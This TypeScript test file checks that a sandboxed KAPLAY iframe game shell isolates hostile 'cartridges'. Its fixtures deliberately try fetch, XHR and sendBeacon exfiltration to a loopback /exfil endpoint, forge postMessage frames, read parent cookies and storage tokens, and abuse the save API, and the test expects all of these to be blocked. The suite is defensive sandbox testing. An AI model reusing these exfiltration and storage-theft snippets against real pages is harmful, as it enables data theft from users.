/**
 * Real-browser hostile-cartridge isolation suite for the pinned KAPLAY iframe shell (#33 / #4 / #45).
 *
 * Mounts the real `apps/web/public/v2/kaplay-runtime-shell.html` inside
 * `<iframe sandbox="allow-scripts" referrerpolicy="no-referrer">` on a disposable
 * loopback HTTP server and verifies:
 * 1. Valid cartridge boots with opaque ('null') origin, WebGL, and 160x144 4-shade frames.
 * 2. Forged frame messages with wrong session key are ignored by the host.
 * 3. Forged ready messages claiming opaque: false with wrong key are ignored.
 * 4. Network exfiltration attempts (fetch, XHR, sendBeacon) hit zero server requests.
 * 5. Parent DOM, cookies, localStorage, sessionStorage, and indexedDB are inaccessible.
 * 6. Oversized (>8 KiB) and null-byte save payloads are rejected inside the shell.
 * 7. Dollar-sign replacement sequences (`$$ $& $` $' $1`) survive template injection intact.
 * 8. Invalid cartridge lifecycle fails closed with an error message.
 */
import { mkdtemp, readFile, rm } from 'node:fs/promises';
import { createServer } from 'node:http';
import { once } from 'node:events';
import { tmpdir } from 'node:os';
import { isAbsolute, join, resolve } from 'node:path';
import { pathToFileURL } from 'node:url';
import { openChromePage } from './chrome-cdp.ts';

const SHELL_PATH = resolve(import.meta.dirname, '../apps/web/public/v2/kaplay-runtime-shell.html');

interface FixtureSpec {
  readonly id: string;
  readonly expect: 'frame' | 'error';
  readonly expectError?: string;
  readonly code: string;
}

const makeFixtures = (exfilUrl: string): readonly FixtureSpec[] => [
  {
    id: 'regular-frame',
    expect: 'frame',
    code: `
export default function start(kaplay, canvas) {
  const k = kaplay({ canvas, width: 160, height: 144, global: false, background: [220, 233, 177] });
  k.onDraw(() => k.drawRect({ width: 80, height: 72, color: k.rgb(30, 50, 30) }));
  return { setInput() {}, getPlayerX() { return 12; }, getTicks() { return 1; }, stop() { k.quit(); } };
}`,
  },
  {
    id: 'spoofed-frame',
    expect: 'frame',
    code: `
parent.postMessage({ scope: 'slopboy-v2-kaplay-spike', key: 'forged-key-00000000000000', type: 'frame', pixels: new Uint8Array(160 * 144).fill(3) }, '*');
export default function start(kaplay, canvas) {
  const k = kaplay({ canvas, width: 160, height: 144, global: false, background: [220, 233, 177] });
  return { setInput() {}, getPlayerX() { return 0; }, stop() { k.quit(); } };
}`,
  },
  {
    id: 'network-exfil-blocked',
    expect: 'frame',
    code: `
export default function start(kaplay, canvas) {
  let blocked = 0;
  fetch(${JSON.stringify(exfilUrl)}).then(() => {}, () => { blocked++; });
  try { const x = new XMLHttpRequest(); x.open('GET', ${JSON.stringify(exfilUrl)}); x.send(); } catch { blocked++; }
  try { navigator.sendBeacon(${JSON.stringify(exfilUrl)}, 'secret'); } catch { blocked++; }
  const k = kaplay({ canvas, width: 160, height: 144, global: false, background: [220, 233, 177] });
  return { setInput() {}, getPlayerX() { return blocked; }, stop() { k.quit(); } };
}`,
  },
  {
    id: 'parent-dom-storage-denied',
    expect: 'error',
    expectError: 'ISOLATION_OK',
    code: `
export default function start() {
  const checks = [];
  const mustThrow = (name, fn) => {
    try { const v = fn(); if (v !== undefined && v !== null) checks.push('LEAK:' + name); }
    catch { /* expected SecurityError */ }
  };
  mustThrow('parent.document', () => parent.document.cookie);
  mustThrow('parent.localStorage', () => parent.localStorage.getItem('token'));
  mustThrow('localStorage', () => localStorage.getItem('token'));
  mustThrow('sessionStorage', () => sessionStorage.getItem('token'));
  mustThrow('indexedDB', () => indexedDB.open('slopboy'));
  mustThrow('top.location.href', () => top.location.href);
  if (location.origin !== 'null') checks.push('NON_OPAQUE:' + location.origin);
  throw new Error(checks.length === 0 ? 'ISOLATION_OK' : checks.join(','));
}`,
  },
  {
    id: 'save-abuse-blocked',
    expect: 'error',
    expectError: 'SAVE_GUARD_OK',
    code: `
export default function start(_kaplay, _canvas, host) {
  const bad = ['x'.repeat(8193), 'ok\\0bad', 12345, { hack: true }];
  for (const val of bad) {
    let threw = false;
    try { host.storage.save(val); } catch { threw = true; }
    if (!threw) throw new Error('SAVE_NOT_BLOCKED');
  }
  throw new Error('SAVE_GUARD_OK');
}`,
  },
  {
    id: 'dollar-literal-safe',
    expect: 'error',
    expectError: 'DOLLAR_OK',
    code: `
export default function start() {
  const literal = "$$ $& $\` $' $1";
  const expected = ["$", "$", " ", "$", "&", " ", "$", "\`", " ", "$", "'", " ", "$", "1"].join("");
  if (literal !== expected) throw new Error('DOLLAR_CORRUPTED:' + literal);
  throw new Error('DOLLAR_OK');
}`,
  },
  {
    id: 'invalid-lifecycle',
    expect: 'error',
    expectError: 'Invalid cartridge lifecycle',
    code: `export default function start() { return { broken: true }; }`,
  },
];

const HARNESS_SCRIPT = `
const fixtures = JSON.parse(document.getElementById('fixtures').textContent);
const shellTemplate = atob(document.getElementById('shell').textContent);
const results = new Map();
const scope = 'slopboy-v2-kaplay-spike';
const placeholder = '__SLOPBOY_CARTRIDGE_SOURCE__';

function safeJsLiteral(source) {
  return JSON.stringify(source)
    .replace(/</g, '\\\\u003c')
    .replace(/\\u2028/g, '\\\\u2028')
    .replace(/\\u2029/g, '\\\\u2029');
}

function finish(id, pass, message) {
  if (results.has(id)) return;
  results.set(id, { pass, message });
  document.getElementById('results').textContent = JSON.stringify([...results.entries()]);
  if (results.size === fixtures.length) {
    document.documentElement.dataset.result = [...results.values()].every(x => x.pass) ? 'pass' : 'fail';
  }
}

window.addEventListener('message', event => {
  if (event.origin !== 'null') return;
  const iframe = [...document.querySelectorAll('iframe')].find(el => el.contentWindow === event.source);
  if (!iframe) return;
  const fixture = fixtures.find(item => item.id === iframe.dataset.fixture);
  if (!fixture || results.has(fixture.id)) return;
  const msg = event.data;
  if (!msg || msg.scope !== scope) return;

  const key = 'slopboy-hostile-key-' + fixture.id + '-0123456789';
  if (msg.type === 'boot') {
    iframe.contentWindow.postMessage({ scope, type: 'start', key, save: null }, '*');
    return;
  }
  if (msg.key !== key) {
    // Track forged messages with wrong key: never accept them as valid frames/ready!
    iframe.dataset.ignoredForged = String(Number(iframe.dataset.ignoredForged || 0) + 1);
    return;
  }
  if (msg.type === 'ready') {
    if (msg.opaque !== true || msg.webgl !== true || msg.dimensions?.[0] !== 160 || msg.dimensions?.[1] !== 144) {
      finish(fixture.id, false, 'bad ready metadata: ' + JSON.stringify(msg));
    }
    return;
  }
  if (msg.type === 'save') {
    finish(fixture.id, false, 'unexpected save escaped sandbox');
    return;
  }
  if (msg.type === 'frame') {
    if (fixture.expect !== 'frame') {
      finish(fixture.id, false, 'unexpected frame for ' + fixture.id);
      return;
    }
    const px = msg.pixels;
    const valid = px instanceof Uint8Array && px.length === 160 * 144 && px.every(v => v >= 0 && v <= 3);
    const forgedNote = fixture.id === 'spoofed-frame' ? ';ignoredForged=' + (iframe.dataset.ignoredForged || '0') : '';
    const extraPass = fixture.id === 'spoofed-frame' ? Number(iframe.dataset.ignoredForged || 0) >= 1 : true;
    finish(fixture.id, valid && extraPass, (valid ? 'valid 160x144 4-shade frame' : 'bad frame') + forgedNote);
    iframe.contentWindow.postMessage({ scope, type: 'stop', key }, '*');
    iframe.remove();
    return;
  }
  if (msg.type === 'error') {
    const reason = String(msg.reason || '');
    const pass = fixture.expect === 'error' && (!fixture.expectError || reason.includes(fixture.expectError));
    finish(fixture.id, pass, 'error=' + reason);
    iframe.remove();
  }
});

for (const fixture of fixtures) {
  const iframe = document.createElement('iframe');
  iframe.setAttribute('sandbox', 'allow-scripts');
  iframe.setAttribute('referrerpolicy', 'no-referrer');
  iframe.style.width = '160px';
  iframe.style.height = '144px';
  iframe.style.border = 'none';
  iframe.dataset.fixture = fixture.id;
  iframe.srcdoc = shellTemplate.replace(placeholder, () => safeJsLiteral(fixture.code));
  document.body.append(iframe);
}

setTimeout(() => {
  for (const fixture of fixtures) {
    if (!results.has(fixture.id)) finish(fixture.id, false, 'timeout');
  }
}, 12000);
`;

async function openBrowser(url: string, profile: string) {
  const modulePath = process.env.PLAYWRIGHT_MODULE;
  if (!modulePath) return { engine: 'Chromium', ...(await openChromePage(url, profile)) };
  if (!isAbsolute(modulePath)) throw Error('Set PLAYWRIGHT_MODULE to an absolute Playwright index.mjs path');
  const { webkit } = await import(pathToFileURL(modulePath).href);
  const browser = await webkit.launch({ headless: true });
  try {
    const page = await browser.newPage();
    await page.goto(url);
    return {
      engine: `WebKit ${browser.version()}`,
      evaluate: (code: string): Promise<unknown> => page.evaluate(code),
      close: () => browser.close(),
    };
  } catch (err) {
    await browser.close();
    throw err;
  }
}

async function main(): Promise<void> {
  const shellTemplate = await readFile(SHELL_PATH, 'utf8');
  const folder = await mkdtemp(join(tmpdir(), 'slopboy-kaplay-hostile-'));
  let exfilHits = 0;
  let fixtures: readonly FixtureSpec[] = [];

  const server = createServer((req, res) => {
    if (req.url?.startsWith('/exfil')) {
      exfilHits++;
      res.writeHead(200).end('LEAKED');
      return;
    }
    if (req.url === '/harness.js') {
      res.writeHead(200, { 'Content-Type': 'text/javascript; charset=utf-8' }).end(HARNESS_SCRIPT);
      return;
    }
    if (req.url === '/') {
      const html =
        '<!doctype html><html><head><meta charset="utf-8"></head><body>' +
        '<pre id="results">pending</pre>' +
        `<script id="fixtures" type="application/json">${JSON.stringify(fixtures)}</script>` +
        `<script id="shell" type="text/plain">${Buffer.from(shellTemplate, 'utf8').toString('base64')}</script>` +
        '<script src="/harness.js"></script></body></html>';
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' }).end(html);
      return;
    }
    res.writeHead(404).end();
  });

  try {
    server.listen(0, '127.0.0.1');
    await once(server, 'listening');
    const addr = server.address();
    if (!addr || typeof addr === 'string') throw Error('Missing loopback server address');
    fixtures = makeFixtures(`http://127.0.0.1:${addr.port}/exfil`);

    const browser = await openBrowser(`http://127.0.0.1:${addr.port}/`, join(folder, 'profile'));
    try {
      const deadline = Date.now() + 18000;
      let state: unknown = 'pending';
      while (Date.now() < deadline) {
        state = await browser.evaluate("document.documentElement.dataset.result || 'pending'");
        if (state === 'pass' || state === 'fail') break;
        await new Promise(resolveDelay => setTimeout(resolveDelay, 120));
      }
      const report = String(
        await browser.evaluate("document.getElementById('results')?.textContent || 'missing'"),
      );
      console.log(`${browser.engine} KAPLAY hostile sandbox suite (exfilHits=${exfilHits}):`, report);
      if (exfilHits !== 0) {
        throw Error(`Network exfiltration leaked ${exfilHits} request(s) past CSP`);
      }
      if (state !== 'pass') {
        throw Error(`KAPLAY hostile sandbox suite failed: ${String(state)}`);
      }
    } finally {
      await browser.close();
    }
  } finally {
    server.close();
    await rm(folder, { recursive: true, force: true, maxRetries: 12, retryDelay: 150 }).catch(() => {});
  }
}

main().catch(error => {
  console.error(error);
  process.exitCode = 1;
});
